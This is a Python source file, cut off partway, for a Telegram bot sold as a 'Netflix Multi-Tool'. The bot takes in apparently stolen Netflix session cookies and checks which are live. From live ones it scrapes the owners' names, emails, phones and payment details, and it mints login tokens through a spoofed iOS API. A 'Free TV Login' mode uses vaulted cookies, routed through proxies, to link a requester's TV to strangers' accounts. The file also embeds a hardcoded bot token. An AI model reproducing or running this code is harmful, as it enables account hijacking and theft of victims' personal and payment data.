#[PORIOT's ORDER IS MY COMMAND 🫡] Netflix Multi-Tool Bot with fully premium custom emoji export strings and card UI.
import os
import re
import json
import logging
import requests
import io
import zipfile
import hashlib
import tempfile
import time
import asyncio
import codecs
import html as html_mod
import random
import string
import threading
from collections import OrderedDict, defaultdict
from datetime import datetime
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, InputFile
from telegram.ext import (
    ApplicationBuilder, CommandHandler, MessageHandler, CallbackQueryHandler,
    filters, ContextTypes
)
from concurrent.futures import ThreadPoolExecutor
from telegram.error import BadRequest
from urllib3.exceptions import InsecureRequestWarning
import urllib.parse

TOKEN = "8725193238:AAGGVOAWKx07AhEewgfkcIbUPo3UpupR9yQ"
OWNER_ID = 8650292769
ADMIN_IDS = [5541778617, 8650292769]

# --- PREMIUM WATERMARK & BRANDING ---
WATERMARK = "Made By <tg-emoji emoji-id=\"5467406098367521267\">👑</tg-emoji> <b>𝙋𝙊𝙍𝙄𝙊𝙏_𝙆𝙀</b> <tg-emoji emoji-id=\"5467406098367521267\">👑</tg-emoji> | @Poriot_ke"

MAX_WORKERS = 20
BATCH_SIZE = 10
dot_length = 5
MAX_LIVE_HITS = 20

COOKIES_DIR = "vault"
PROXY_FILE = "proxy.txt"
REQUEST_TIMEOUT = 20
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"

REQUIRED_COOKIES = ("NetflixId",)
OPTIONAL_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_COOKIE_NAMES = set(REQUIRED_COOKIES + OPTIONAL_COOKIES)
CANONICAL_NAMES = {name.lower(): name for name in ALL_COOKIE_NAMES}

cookie_lock = threading.Lock()
tv_stats_lock = threading.Lock()

tv_stats = {
    "total_logins": 0,
    "successful": 0,
    "failed": 0,
    "codes_rejected": 0,
    "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
}

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

SPACER = "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"

# --- CARD UI MESSAGES ---
START_MSG = (
    '<b><tg-emoji emoji-id="5431577498364158238">📊</tg-emoji> 𝙉𝙀𝙏𝙁𝙇𝙄𝙓 𝙈𝙐𝙇𝙏𝙄-𝙏𝙊𝙊𝙇 𝘽𝙊𝙏</b>\n\n'
    '<blockquote><i>'
    '<tg-emoji emoji-id="5451732530048802485">⏳</tg-emoji> <b>[ Step 1 ]</b> Choose mode below\n\n'
    '<tg-emoji emoji-id="5334882760735885832">📝</tg-emoji> <b>[ Step 2 ]</b> Upload .txt/.json/.zip file\n\n'
    '<tg-emoji emoji-id="5427009714745517609">✅</tg-emoji> <b>[ Step 3 ]</b> Get verified results\n'
    f'{SPACER}'
    '</i></blockquote>\n\n'
    '<blockquote expandable><i>'
    f'{WATERMARK}\n'
    '</i></blockquote>'
    '<a href="https://t.me/nativecodes">&#x200E;</a>'
)

# --- MARKUPS WITH BUTTON ICONS & STYLES ---
MAIN_MARKUP = InlineKeyboardMarkup([
    [
        InlineKeyboardButton("Check Account", callback_data="mode_check", icon_custom_emoji_id="5877485980901971030", style="primary"),
        InlineKeyboardButton("Get NF Token", callback_data="mode_nftoken", icon_custom_emoji_id="5807465992363710697", style="primary")
    ],
    [
        InlineKeyboardButton("Clean Cookies", callback_data="mode_clean", icon_custom_emoji_id="5258420634785947640", style="primary"),
        InlineKeyboardButton("Free TV Login", callback_data="mode_tvlogin", icon_custom_emoji_id="5807868868886009920", style="success")
    ]
])

CHECK_MARKUP = InlineKeyboardMarkup([
    [InlineKeyboardButton("Start Checking", callback_data="start_check", icon_custom_emoji_id="5875506366050734240", style="success")]
])

STOP_MARKUP = InlineKeyboardMarkup([
    [
        InlineKeyboardButton("Stop", callback_data="stop_check", icon_custom_emoji_id="5258226313285607065", style="danger"),
        InlineKeyboardButton("Get Hits", callback_data="get_hits", icon_custom_emoji_id="5258477770735885832", style="primary")
    ]
])

RESULT_MARKUP = InlineKeyboardMarkup([
    [
        InlineKeyboardButton("Get as .txt", callback_data="result_txt", icon_custom_emoji_id="5258477770735885832", style="primary"),
        InlineKeyboardButton("Get as .zip", callback_data="result_zip", icon_custom_emoji_id="5875206779196935950", style="success")
    ]
])

logging.basicConfig(level=logging.INFO)
log = logging.getLogger(__name__)

user_locks = defaultdict(asyncio.Lock)
user_state = {}
user_executors = {}
user_tasks = {}

def safe_filename(name):
    return re.sub(r'[^a-zA-Z0-9_\-\.]', '_', name)

def clean_unicode(val):
    if not isinstance(val, str):
        return val
    try:
        val = codecs.decode(val, 'unicode_escape')
    except:
        pass
    try:
        val = html_mod.unescape(val)
    except:
        pass
    val = val.encode('utf-8', errors='replace').decode('utf-8', errors='replace')
    val = ''.join(c for c in val if ord(c) >= 32 or c in '\n\r\t')
    return val

def safe_html(text):
    if not text:
        return "Unknown"
    text = clean_unicode(str(text))
    text = text.encode('ascii', errors='replace').decode('ascii', errors='replace')
    return text

def dict_to_netscape(cookie_dict, domain=".netflix.com"):
    expiry = int(time.time()) + 180 * 24 * 3600
    lines = ["# Netscape HTTP Cookie File"]
    for k, v in cookie_dict.items():
        lines.append(f"{domain}\tTRUE\t/\tFALSE\t{expiry}\t{k}\t{v}")
    return "\n".join(lines)

EMAIL_RE = re.compile(r'([A-Za-z0-9._%+-]{2})[A-Za-z0-9._%+-]*(@[A-Za-z0-9.-]+\.[A-Za-z]{2,})')
PHONE_RE = re.compile(r'(\+?\d{2})\d{2,}(\d{2})')

def scrub_email(m):
    return f"{m.group(1)}***{m.group(2)}"

def scrub_phone(m):
    return f"{m.group(1)}******{m.group(2)}"

def scrub_text(text: str) -> str:
    if not text:
        return "Unknown"
    text = safe_html(text)
    text = EMAIL_RE.sub(scrub_email, text)
    text = PHONE_RE.sub(scrub_phone, text)
    return text

NETFLIX_COOKIE_NAMES = {
    "NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent", 
    "flwssn", "memclid", "profilesNewSession", "clSharedContext"
}

def parse_cookie_file(text):
    text = text.strip()
    results = []
    try:
        if text.startswith("{") or text.startswith("["):
            obj = json.loads(text)
            if isinstance(obj, dict):
                cookie_dict = {k: str(v) for k, v in obj.items() if k in NETFLIX_COOKIE_NAMES}
                if cookie_dict.get('NetflixId'):
                    results.append(("json_block", cookie_dict))
                if "cookies" in obj and isinstance(obj["cookies"], list):
                    merged = {}
                    for cookie in obj["cookies"]:
                        if isinstance(cookie, dict) and "name" in cookie and "value" in cookie:
                            if cookie["name"] in NETFLIX_COOKIE_NAMES:
                                merged[cookie["name"]] = cookie["value"]
                    if merged.get('NetflixId'):
                        results.append(("json_cookies", merged))
            elif isinstance(obj, list):
                merged = {}
                for cookie in obj:
                    if isinstance(cookie, dict):
                        name = cookie.get("name") or cookie.get("key")
                        value = cookie.get("value")
                        if name and value and name in NETFLIX_COOKIE_NAMES:
                            merged[name] = value
                if merged.get('NetflixId'):
                    results.append(("json_list", merged))
    except:
        pass

    netscape_entries = []
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        if line.startswith("#") and not line.startswith("#HttpOnly_"):
            continue
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_"):]
        parts = line.split("\t")
        if len(parts) >= 7:
            name = parts[5]
            value = parts[6]
            if name in NETFLIX_COOKIE_NAMES:
                domain = parts[0].replace("#HttpOnly_", "")
                netscape_entries.append({
                    "name": name, "value": value,
                    "domain": domain, "path": parts[2],
                    "secure": parts[3], "expires": parts[4]
                })
    
    if netscape_entries:
        netflix_ids = [(i, e) for i, e in enumerate(netscape_entries) if e["name"] == "NetflixId"]
        for nf_idx, nf_entry in netflix_ids:
            cookie_set = {"NetflixId": nf_entry["value"]}
            for entry in netscape_entries:
                if entry["name"] != "NetflixId":
                    cookie_set[entry["name"]] = entry["value"]
            results.append((f"netscape_{nf_idx}", cookie_set))
        if not netflix_ids:
            merged = {}
            for e in netscape_entries:
                merged[e["name"]] = e["value"]
            if merged:
                results.append(("netscape_all", merged))
    
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        sc = {}
        for part in line.split(";"):
            part = part.strip()
            if "=" in part:
                k, v = part.split("=", 1)
                k, v = k.strip(), v.strip()
                if k in NETFLIX_COOKIE_NAMES:
                    sc[k] = v
        if sc.get('NetflixId'):
            results.append((f"semicolon_{len(results)}", sc))

    kv = {}
    for line in text.splitlines():
        line = line.strip()
        if "=" in line and not line.startswith("#"):
            k, v = line.split("=", 1)
            k, v = k.strip(), v.strip()
            if k in NETFLIX_COOKIE_NAMES:
                kv[k] = v
    if kv.get('NetflixId'):
        results.append(("keyvalue", kv))

    nf_pattern = r'NetflixId\s*[:=]\s*([^\s;,\n"\']{20,})'
    nf_matches = re.findall(nf_pattern, text, re.IGNORECASE)
    for nf_val in nf_matches:
        nf_val = nf_val.strip('"\'')
        cs = {"NetflixId": nf_val}
        for cn in NETFLIX_COOKIE_NAMES - {"NetflixId"}:
            m = re.search(rf'{cn}\s*[:=]\s*([^\s;,\n"\']+)', text, re.IGNORECASE)
            if m:
                cs[cn] = m.group(1).strip('"\'')
        results.append((f"regex_{len(results)}", cs))
    
    return results

async def extract_cookies_from_zip(zip_path):
    cookies = []
    with zipfile.ZipFile(zip_path, 'r') as z:
        for info in z.infolist():
            if info.is_dir() or info.filename.startswith('__MACOSX') or info.filename.startswith('.'):
                continue
            if info.filename.lower().endswith(('.txt', '.json')):
                with z.open(info) as f:
                    try:
                        content = f.read().decode('utf-8', errors='ignore')
                        c = parse_cookie_file(content)
                        for idx, (blockname, cc) in enumerate(c):
                            cookies.append((f"{safe_filename(info.filename)}_{idx}", cc))
                    except:
                        continue
    return cookies

def check_netflix_cookie(cookie_dict):
    if not cookie_dict.get('NetflixId'):
        return {'ok': False, 'reason': 'No NetflixId', 'cookie': cookie_dict}
    
    session = requests.Session()
    session.cookies.update(cookie_dict)
    headers = {
        'User-Agent': USER_AGENT,
        'Accept': 'text/html,application/xhtml+xml',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate',
    }
    
    try:
        urls = [
            'https://www.netflix.com/YourAccount',
            'https://www.netflix.com/account',
            'https://www.netflix.com/account/membership',
        ]
        
        resp = None
        txt = ""
        for url in urls:
            try:
                r = session.get(url, headers=headers, timeout=25, allow_redirects=True)
                if r.status_code == 200 and 'Account' in r.text:
                    resp = r
                    txt = r.text
                    break
            except:
                continue
        
        if not resp or resp.status_code != 200:
            return {'ok': False, 'reason': f'HTTP {resp.status_code if resp else "error"}', 'cookie': cookie_dict}

        if 'login' in resp.url.lower() or 'signin' in resp.url.lower():
            return {'ok': False, 'reason': 'Redirected to login', 'cookie': cookie_dict}
        
        def find(pattern):
            m = re.search(pattern, txt)
            return safe_html(m.group(1)) if m else None

        name = find(r'"accountOwnerName"\s*:\s*"([^"]+)"') or find(r'"firstName"\s*:\s*"([^"]+)"')
        plan_raw = find(r'localizedPlanName.{1,50}?value":"([^"]+)"') or find(r'"planName"\s*:\s*"([^"]+)"')
        plan = clean_unicode(plan_raw) if plan_raw else None
        country = find(r'"countryOfSignup"\s*:\s*"([^"]+)"') or find(r'"countryCode"\s*:\s*"([^"]+)"') or find(r'"currentCountry"\s*:\s*"([^"]+)"')
        email = find(r'"emailAddress"\s*:\s*"([^"]+)"') or find(r'"email"\s*:\s*"([^"]+)"') or find(r'"loginId"\s*:\s*"([^"]+)"')
        member_since = find(r'"memberSince":"([^"]+)"')
        next_billing = find(r'"nextBillingDate":\{[^}]*"date":"([^T"]+)"') or find(r'"nextBilling"[^}]*"value":"([^"]+)"')
        plan_price = find(r'"planPrice":\{"fieldType":"String","value":"([^"]+)"') or find(r'"formattedPlanPrice"\s*:\s*"([^"]+)"')
        payment = find(r'"paymentMethod":\{"fieldType":"String","value":"([^"]+)"') or find(r'"paymentMethodType"\s*:\s*"([^"]+)"')
        card = find(r'"paymentCardDisplayString"\s*:\s*"([^"]+)"') or find(r'"displayText"\s*:\s*"([^"]+)"')
        phone = find(r'"phoneNumberDigits":\{[^}]*"value":"([^"]+)"') or find(r'"phoneNumber"\s*:\s*"([^"]+)"')
        phone_ver = "Yes" if re.search(r'"isVerified":true', txt) else "No" if re.search(r'"isVerified":false', txt) else None
        quality = find(r'"videoQuality":\{"fieldType":"String","value":"([^"]+)"') or find(r'"maxVideoQuality"\s*:\s*"([^"]+)"')
        streams = find(r'"maxStreams":\{"fieldType":"Numeric","value":([0-9]+)') or find(r'"maxStreams"\s*:\s*"?([0-9]+)"?')
        hold = "Yes" if re.search(r'"isUserOnHold":true', txt) else "No" if re.search(r'"isUserOnHold":false', txt) else None
        extra = "Yes" if re.search(r'"showExtraMemberSection":\{"fieldType":"Boolean","value":true', txt) else "No" if re.search(r'"showExtraMemberSection"', txt) else None
        email_ver = "Yes" if re.search(r'"emailVerified"\s*:\s*true', txt) else "No" if re.search(r'"emailVerified"\s*:\s*false', txt) else None
        guid = find(r'"userGuid":\s*"([^"]+)"') or find(r'"ownerGuid"\s*:\s*"([^"]+)"')
        
        status_match = re.search(r'"membershipStatus":\s*"([^"]+)"', txt)
        ms = status_match.group(1) if status_match else None

        is_prem = ms == 'CURRENT_MEMBER' if ms else bool(plan and 'free' not in str(plan).lower())
        has_data = any([name, email, country, plan, ms, guid])
        is_valid = has_data and 'Account' in txt
        
        if not is_valid and not has_data:
            return {'ok': False, 'reason': 'No account data found', 'cookie': cookie_dict}

        profiles = []
        try:
            rp = session.get("https://www.netflix.com/ManageProfiles", timeout=15)
            if rp.status_code == 200:
                profiles = re.findall(r'"profileName"\s*:\s*"([^"]+)"', rp.text) or re.findall(r'"displayName"\s*:\s*"([^"]+)"', rp.text) or re.findall(r'"name"\s*:\s*"([^"]+)"', rp.text)
        except:
            pass
        profiles_str = ", ".join([safe_html(p) for p in profiles]) if profiles else None
        
        return {
            'ok': True,
            'premium': is_prem,
            'name': name or 'Unknown',
            'country': country or 'Unknown',
            'plan': plan or 'Unknown',
            'plan_price': plan_price or 'Unknown',
            'member_since': member_since or 'Unknown',
            'next_billing': next_billing or 'Unknown',
            'payment_method': payment or 'Unknown',
            'masked_card': card or 'Unknown',
            'phone': phone or 'Unknown',
            'phone_verified': phone_ver or 'Unknown',
            'video_quality': quality or 'Unknown',
            'max_streams': streams or 'Unknown',
            'on_payment_hold': hold or 'Unknown',
            'extra_member': extra or 'Unknown',
            'email_verified': email_ver or 'Unknown',
            'email': email or 'Unknown',
            'profiles': profiles_str or 'Unknown',
            'user_guid': guid or 'Unknown',
            'membership_status': ms or 'Unknown',
            'cookie': cookie_dict
        }
    except Exception as e:
        return {'ok': False, 'reason': str(e), 'cookie': cookie_dict}

def generate_nftoken(cookie_dict):
    netflix_id = cookie_dict.get('NetflixId')
    if not netflix_id:
        return None, "No NetflixId"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    try:
        r = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=20, verify=False)
        r.raise_for_status()
        data = r.json()
        td = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
        token = td.get("token")
        expires = td.get("expires")
        if not token:
            return None, "Dead cookie"
        if isinstance(expires, int) and len(str(expires)) == 13:
            expires //= 1000
        expiry = datetime.fromtimestamp(expires).strftime("%Y-%m-%d %H:%M:%S UTC") if expires else "Unknown"
        return {'token': token, 'expires': expiry, 'expires_unix': expires}, None
    except Exception as e:
        return None, str(e)

def parse_proxy_line(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    m = re.match(r'^(https?|socks5h?)://(?:([^:@]+):([^@]+)@)?([^:]+):(\d+)$', line, re.IGNORECASE)
    if m:
        s, u, p, h, port = m.groups()
        url = f"{s}://{u}:{p}@{h}:{port}" if u else f"{s}://{h}:{port}"
        return {"http": url, "https": url}
    m = re.match(r'^([^:]+):(\d+)$', line)
    if m:
        return {"http": f"http://{m.group(1)}:{m.group(2)}", "https": f"http://{m.group(1)}:{m.group(2)}"}
    return None

def load_proxies():
    proxies = []
    if os.path.exists(PROXY_FILE):
        with open(PROXY_FILE, "r", encoding="utf-8") as f:
            for line in f:
                p = parse_proxy_line(line)
                if p:
                    proxies.append(p)
    return proxies

proxies_list = load_proxies()

def canonicalize_name(name):
    return CANONICAL_NAMES.get(str(name or "").strip().lower(), str(name or "").strip())

def is_netflix_cookie(domain, name):
    return canonicalize_name(name) in ALL_COOKIE_NAMES or "netflix." in str(domain or "").lower()

def extract_cookie_dict_tv(content):
    entries = {}
    for line in content.splitlines():
        line = line.strip()
        if not line:
            continue
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_"):]
        parts = line.split("\t")
        if len(parts) >= 7:
            name = canonicalize_name(parts[5])
            if is_netflix_cookie(parts[0], name):
                entries[name] = parts[6]
    
    if entries.get("NetflixId"):
        return entries

    try:
        data = json.loads(content)
        if isinstance(data, dict):
            data = data.get("cookies") or data.get("items") or [data]
        if isinstance(data, list):
            for c in data:
                if isinstance(c, dict):
                    name = canonicalize_name(c.get("name", ""))
                    if is_netflix_cookie(c.get("domain", ""), name):
                        entries[name] = str(c.get("value", ""))
    except:
        pass
    
    if entries.get("NetflixId"):
        return entries
    
    for cn in ALL_COOKIE_NAMES:
        m = re.search(rf'{cn}\s*[:=]\s*([^\s;,\n"\']+)', content, re.IGNORECASE)
        if m:
            entries[cn] = m.group(1).strip('"\'')
    
    return entries if entries.get("NetflixId") else None

def validate_cookie_tv(cookies, proxy=None):
    session = requests.Session()
    session.cookies.update(cookies)
    headers = {
        "User-Agent": USER_AGENT,
        "Accept": "text/html,application/xhtml+xml",
        "Accept-Language": "en-US,en;q=0.9",
    }
    try:
        r = session.get("https://www.netflix.com/YourAccount", headers=headers, 
                       proxies=proxy, timeout=REQUEST_TIMEOUT, verify=False, allow_redirects=True)
        if 'login' in r.url.lower() or 'signin' in r.url.lower() or r.status_code != 200:
            return False, None, None

        country_match = re.search(r'"countryOfSignup"\s*:\s*"([^"]+)"', r.text) or re.search(r'"currentCountry"\s*:\s*"([^"]+)"', r.text) or re.search(r'"countryCode"\s*:\s*"([^"]+)"', r.text)
        plan_match = re.search(r'"localizedPlanName".*?"value":"([^"]+)"', r.text) or re.search(r'"planName"\s*:\s*"([^"]+)"', r.text)
        
        country = country_match.group(1) if country_match else None
        plan = plan_match.group(1) if plan_match else "Unknown"

        return ('Account' in r.text or 'membershipStatus' in r.text) and country is not None, country, plan
    except:
        return False, None, None

def extract_auth_url(html_text):
    patterns = [
        r'name="authURL"\s+value="([^"]+)"',
        r'authURL["\']?\s*[:=]\s*["\']([^"]+)["\']',
        r'authURL=([^&\s"\']+)',
        r'value="(c1\.[^"]+)"',
    ]
    for pat in patterns:
        m = re.search(pat, html_text)
        if m:
            return urllib.parse.unquote(m.group(1))
    m = re.search(r'c1\.[a-zA-Z0-9%+=/_-]+', html_text)
    return m.group(0) if m else None

def submit_tv_code(session, tv_code, proxy=None):
    url = "https://www.netflix.com/tv8"
    headers = {
        "User-Agent": USER_AGENT,
        "Accept": "text/html,application/xhtml+xml",
        "Accept-Language": "en-US,en;q=0.9",
    }
    try:
        r = session.get(url, headers=headers, proxies=proxy, timeout=REQUEST_TIMEOUT, verify=False)
        if r.status_code != 200:
            return {"success": False, "error": f"TV page unavailable (HTTP {r.status_code})"}
    except Exception as e:
        return {"success": False, "error": f"Connection failed: {str(e)[:50]}"}
    
    auth_url = extract_auth_url(r.text)
    if not auth_url:
        return {"success": False, "error": "Could not load activation page"}

    form_data = {
        "flow": "websiteSignUp",
        "authURL": auth_url,
        "flowMode": "enterTvLoginRendezvousCode",
        "withFields": "tvLoginRendezvousCode,isTvUrl2",
        "code": tv_code,
        "tvLoginRendezvousCode": tv_code,
        "action": "nextAction",
    }
    
    post_headers = {
        **headers,
        "Content-Type": "application/x-www-form-urlencoded",
        "Referer": "https://www.netflix.com/tv8",
        "Origin": "https://www.netflix.com",
    }
    
    try:
        r = session.post(url, data=form_data, headers=post_headers, 
                        proxies=proxy, timeout=REQUEST_TIMEOUT, verify=False, 
                        allow_redirects=True)
    except Exception as e:
        return {"success": False, "error": f"Activation request failed: {str(e)[:50]}"}

    final_url = r.url
    if "/tv/out/success" in final_url.lower() or ("success" in final_url.lower() and "tv" in final_url.lower()):
        return {"success": True, "error": None}

    success_patterns = [
        r"your tv is ready", r"tu tv est[aá] lista", r"sua tv est[aá] pronta",
        r"votre t[ée]l[ée] est pr[eê]t", r"dein tv ist bereit", r"la tua tv [eè] pronta",
        r"tv'niz hazır", r"t[ée]l[ée]vision activ[ée]", r"successfully activated",
    ]
    
    text_clean = re.sub(r'<[^>]+>', ' ', r.text)
    text_clean = html_mod.unescape(text_clean)
    text_clean = re.sub(r'\s+', ' ', text_clean).strip().lower()
    
    for pat in success_patterns:
        if re.search(pat, text_clean):
            return {"success": True, "error": None}

    error_patterns = [
        r"that code wasn'?t right", r"code (is )?(incorrect|invalid|wrong|expired)",
        r"try again", r"c[oó]digo (es |incorrecto|inv[aá]lido)", r"int[ée]ntalo de nuevo",
        r"code (est |incorrect|invalide)", r"code (ist |ung[uü]ltig|falsch)",
        r"codice (non [eè] |sbagliato)", r"kod (yanlış|ge[çc]ersiz)",
        r"код (неверный|неправильный)", r"代码(有误|错误|无效)", r"코드(가|는)?(잘못|틀렸)",
    ]
    
    for pat in error_patterns:
        if re.search(pat, text_clean):
            return {"success": False, "error": "Invalid or expired TV code"}

    if "/tv/" in final_url.lower() and "code" not in final_url.lower():
        return {"success": True, "error": None}
    
    return {"success": False, "error": f"Unknown response (URL: {final_url[:50]})"}

def get_vault_cookies():
    if not os.path.exists(COOKIES_DIR):
        return []
    return [f for f in os.listdir(COOKIES_DIR) if f.lower().endswith((".txt", ".json"))]

def get_random_cookie_file():
    with cookie_lock:
        files = get_vault_cookies()
        if not files:
            return None, None
        filename = random.choice(files)
        filepath = os.path.join(COOKIES_DIR, filename)
        try:
            with open(filepath, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
            os.remove(filepath)
            return filename, content
        except:
            return None, None

def count_vault_cookies():
    return len(get_vault_cookies())

def process_tv_login(tv_code):
    max_attempts = min(100, max(count_vault_cookies() * 2, 50))
    attempts = 0
    tried_countries = []
    
    while attempts < max_attempts:
        attempts += 1
        filename, content = get_random_cookie_file()
        if not filename:
            return {"success": False, "error": "no_cookies_left"}
        
        cookies = extract_cookie_dict_tv(content)
        if not cookies or not cookies.get('NetflixId'):
            continue
        
        proxy = random.choice(proxies_list) if proxies_list else None
        valid, country, plan = validate_cookie_tv(cookies, proxy)
        if not valid:
            continue
        
        if country:
            tried_countries.append(country)

        session = requests.Session()
        session.cookies.update(cookies)
        result = submit_tv_code(session, tv_code, proxy)
        result["country"] = country
        result["plan"] = plan
        result["cookie_file"] = filename
        result["tried_countries"] = tried_countries
        
        if result["success"] or "Invalid" in str(result.get("error", "")) or "expired" in str(result.get("error", "")).lower():
            return result
            
    return {"success": False, "error": "all_cookies_failed", "tried_countries": tried_countries}

BRAILLE = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]

async def animate_message(ctx, chat_id, msg_id, stop_event):
    idx = 0
    while not stop_event.is_set():
        f = BRAILLE[idx % len(BRAILLE)]
        try:
            await ctx.bot.edit_message_text(
                chat_id=chat_id, message_id=msg_id,
                text=f"<b><tg-emoji emoji-id=\"5451732530048802485\">⏳</tg-emoji> Searching Vault...</b>\n\n"
                     f"<blockquote><i>{f} Testing cookies against Netflix nodes...\nPlease wait...{SPACER}</i></blockquote>",
                parse_mode='HTML'
            )
        except:
            pass
        idx += 1
        await asyncio.sleep(0.3)

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    async with user_locks[user_id]:
        if user_state.get(user_id, {}).get('busy'):
            await update.message.reply_html("⚠️ Already processing. Please stop first.", reply_markup=STOP_MARKUP)
            return
        user_state[user_id] = {'mode': 'check', 'cookies': [], 'stop': False, 'busy': False}
        await update.message.reply_html(START_MSG, reply_markup=MAIN_MARKUP)

async def mode_button(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    chat_id = query.message.chat_id
    async with user_locks[user_id]:
        if user_state.get(user_id, {}).get('busy'):
            await query.answer("Already processing!")
            return
        
        modes = {
            "mode_check": ("check", "🔍 Account Check mode! Upload file."),
            "mode_nftoken": ("nftoken", "🔑 NF Token mode! Upload file."),
            "mode_clean": ("clean", "🧹 Clean Cookies mode! Upload messy file."),
            "mode_tvlogin": ("tvlogin", None),
        }
        
        if query.data in modes:
            mode, msg = modes[query.data]
            user_state[user_id] = {'mode': mode, 'cookies': [], 'stop': False, 'busy': False}
            
            if mode == "tvlogin":
                await query.answer("📺 Free TV Login activated!")
                card_tv = (
                    "<b><tg-emoji emoji-id=\"5807868868886009920\">🏠</tg-emoji> Free TV Login Mode</b>\n\n"
                    "<blockquote><i>"
                    "<tg-emoji emoji-id=\"5427009714745517609\">✅</tg-emoji> <b>1.</b> Open Netflix on your TV\n\n"
                    "<tg-emoji emoji-id=\"5188217332748527444\">🔍</tg-emoji> <b>2.</b> Get the 8-digit code from screen\n\n"
                    "<tg-emoji emoji-id=\"5875506366050734240\">🚀</tg-emoji> <b>3.</b> Send: <code>/tv YOUR_CODE</code>\n\n"
                    f"<tg-emoji emoji-id=\"5807465992363710697\">💎</tg-emoji> <b>Vault Cookies:</b> {count_vault_cookies()}\n"
                    f"{SPACER}"
                    "</i></blockquote>"
                )
                await context.bot.send_message(chat_id, card_tv, parse_mode='HTML')
            else:
                await query.answer(msg)
                card_up = (
                    f"<b><tg-emoji emoji-id=\"5334882760735885832\">📝</tg-emoji> {msg}</b>\n\n"
                    f"<blockquote><i>"
